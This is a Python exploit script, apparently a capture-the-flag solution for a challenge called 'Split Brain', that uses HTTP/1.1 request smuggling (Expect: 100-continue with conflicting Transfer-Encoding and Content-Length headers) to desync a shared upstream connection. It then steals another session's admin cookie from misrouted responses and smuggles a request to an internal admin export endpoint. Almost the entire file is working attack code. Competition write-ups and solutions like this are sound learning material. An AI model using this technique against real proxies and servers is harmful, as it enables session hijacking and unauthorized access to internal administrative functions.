#!/usr/bin/env python3
"""Split Brain: HTTP/1.1 request smuggling to desync the per-session upstream.

Edge: with Expect: 100-continue it skips its TE/CL sanity checks and reads
Content-Length bytes. Origin: any Transfer-Encoding makes it ignore the body,
so the bytes we sent are parsed as the next request on the shared keep-alive
upstream. Shift the response queue by one and read the console agent's login
response (Set-Cookie), then smuggle the export request with that cookie.
"""
import os
import socket
import sys
import time

HOST = "web.ctf.yogosha.com"
PORT = int(sys.argv[1]) if len(sys.argv) > 1 else 8001
SID = "sess-" + os.urandom(8).hex()


def connect():
    s = socket.create_connection((HOST, PORT), timeout=10)
    s.settimeout(10)
    return s


def read_response(f):
    line = f.readline()
    if not line:
        raise EOFError
    status = line.decode("latin-1").strip()
    headers = {}
    while True:
        h = f.readline()
        if h in (b"\r\n", b"\n", b""):
            break
        k, _, v = h.decode("latin-1").partition(":")
        headers[k.strip().lower()] = v.strip()
    body = b""
    if headers.get("transfer-encoding", "").lower() == "chunked":
        while True:
            size = int(f.readline().split(b";")[0], 16)
            if size == 0:
                while f.readline() not in (b"\r\n", b"\n", b""):
                    pass
                break
            body += f.read(size)
            f.read(2)
    elif "content-length" in headers:
        body = f.read(int(headers["content-length"]))
    return status, headers, body


def plain_get(sock):
    req = ("GET / HTTP/1.1\r\nHost: front.local\r\n"
           f"X-StreamFront-Session: {SID}\r\nConnection: keep-alive\r\n\r\n")
    sock.sendall(req.encode())
    return read_response(sock.makefile("rb", buffering=0))


def smuggle(sock, inner: bytes):
    head = ("GET /health HTTP/1.1\r\nHost: front.local\r\n"
            f"X-StreamFront-Session: {SID}\r\n"
            "Expect: 100-continue\r\n"
            "Transfer-Encoding: identity\r\n"
            f"Content-Length: {len(inner)}\r\nConnection: keep-alive\r\n\r\n")
    sock.sendall(head.encode() + inner)
    return read_response(sock.makefile("rb", buffering=0))


def main():
    sock = connect()
    smuggled = (b"GET /?probe=1 HTTP/1.1\r\nHost: front.local\r\n"
                b"Connection: keep-alive\r\n\r\n")
    print("desync:", smuggle(sock, smuggled)[0])

    token = None
    sock2 = connect()
    for i in range(120):
        try:
            status, headers, body = plain_get(sock2)
        except (EOFError, OSError) as e:
            sock2 = connect()
            continue
        sc = headers.get("set-cookie", "")
        if "adminsession=" in sc:
            token = sc.split("adminsession=", 1)[1].split(";", 1)[0]
            print("captured admin session after", i, "reads:", token)
            break
        time.sleep(0.05)
    if not token:
        print("no admin cookie captured")
        return

    inner = (b"GET /internal/admin/export HTTP/1.1\r\nHost: admin.internal\r\n"
             b"Cookie: adminsession=" + token.encode() + b"\r\n"
             b"Connection: keep-alive\r\n\r\n")
    sock3 = connect()
    print("export desync:", smuggle(sock3, inner)[0])
    sock4 = connect()
    for i in range(120):
        try:
            status, headers, body = plain_get(sock4)
        except (EOFError, OSError):
            sock4 = connect()
            continue
        if b"HTL{" in body:
            text = body.decode(errors="replace")
            print(text)
            return
        time.sleep(0.05)
    print("flag not observed")


if __name__ == "__main__":
    main()
